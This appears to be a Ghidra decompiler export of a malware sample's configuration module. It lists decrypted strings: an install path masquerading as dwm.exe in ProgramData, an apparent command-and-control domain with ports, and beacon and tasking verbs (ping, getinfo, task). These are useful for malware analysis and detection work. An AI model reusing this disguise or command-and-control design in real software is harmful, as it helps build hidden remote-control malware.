/*
 * agent/config.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 14   range: 0x140001000 - 0x1400014b0
 *
 * decrypted strings in this module:
 *   0x1400010f0  "C:\ProgramData\Windows\Microsoft\dwm.exe"
 *   0x140001140  "moooooooooooops.cv"
 *   0x140001190  "406"
 *   0x1400011e0  "408"
 *   0x140001230  "8706418256"
 *   0x140001280  "1.0.0"
 *   0x1400012d0  "ready;"
 *   0x140001320  ";version;"
 *   0x140001370  "ping"
 *   0x1400013c0  "pong"
 *   0x140001410  "getinfo"
 *   0x140001460  "info;"
 *   0x1400014b0  "task"
 */

/* ---- config_init @ 0x140001000 ---- */
void config_init(void)

{
  DAT_1400ab0a0 = str_1400010f0() /* "C:\ProgramData\Windows\Microsoft\dwm.exe" */;
  DAT_1400ab0a8 = str_140001140() /* "moooooooooooops.cv" */;
  DAT_1400ab0f8 = str_140001190() /* "406" */;
  DAT_1400ab100 = str_1400011e0() /* "408" */;
  DAT_1400ab098 = str_140001230() /* "8706418256" */;
  DAT_1400ab090 = str_140001280() /* "1.0.0" */;
  DAT_1400ab0b0 = str_1400012d0() /* "ready;" */;
  DAT_1400ab0b8 = str_140001320() /* ";version;" */;
  DAT_1400ab0c0 = str_140001370() /* "ping" */;
  DAT_1400ab0c8 = str_1400013c0() /* "pong" */;
  DAT_1400ab0d0 = str_140001410() /* "getinfo" */;
  DAT_1400ab0d8 = str_140001460() /* "info;" */;
  DAT_1400ab0e0 = str_1400014b0() /* "task" */;
  return;
}

/* ---- str_1400010f0 @ 0x1400010f0 ---- */
longlong str_1400010f0(void)

{
  FUN_1400a4750(0x1400a7064,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x10);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x10;
}

/* ---- str_140001140 @ 0x140001140 ---- */
longlong str_140001140(void)

{
  FUN_1400a4860(0x1400a70b6,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x70);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x70;
}

/* ---- str_140001190 @ 0x140001190 ---- */
longlong str_140001190(void)

{
  FUN_1400a48c0(0x1400a70dc,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x96);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x96;
}

/* ---- str_1400011e0 @ 0x1400011e0 ---- */
longlong str_1400011e0(void)

{
  FUN_1400a48c0(0x1400a70e0,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x9a);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x9a;
}

/* ---- str_140001230 @ 0x140001230 ---- */
longlong str_140001230(void)

{
  FUN_1400a49b0(0x1400a70e4,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x9e);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x9e;
}

/* ---- str_140001280 @ 0x140001280 ---- */
longlong str_140001280(void)

{
  FUN_1400a4a10(0x1400a70ef,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xa9);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xa9;
}

/* ---- str_1400012d0 @ 0x1400012d0 ---- */
longlong str_1400012d0(void)

{
  FUN_1400a4a70(0x1400a70f5,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xaf);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xaf;
}

/* ---- str_140001320 @ 0x140001320 ---- */
longlong str_140001320(void)

{
  FUN_1400a4ad0(0x1400a70fc,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xb6);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xb6;
}

/* ---- str_140001370 @ 0x140001370 ---- */
longlong str_140001370(void)

{
  FUN_1400a4b30(0x1400a7106,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xc0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xc0;
}

/* ---- str_1400013c0 @ 0x1400013c0 ---- */
longlong str_1400013c0(void)

{
  FUN_1400a4b30(0x1400a710b,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xc5);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xc5;
}

/* ---- str_140001410 @ 0x140001410 ---- */
longlong str_140001410(void)

{
  FUN_1400a4b90(0x1400a7110,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xca);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xca;
}

/* ---- str_140001460 @ 0x140001460 ---- */
longlong str_140001460(void)

{
  FUN_1400a4a10(0x1400a7118,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xd2);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xd2;
}

/* ---- str_1400014b0 @ 0x1400014b0 ---- */
longlong str_1400014b0(void)

{
  FUN_1400a4b30(0x1400a711e,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xd8);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xd8;
}

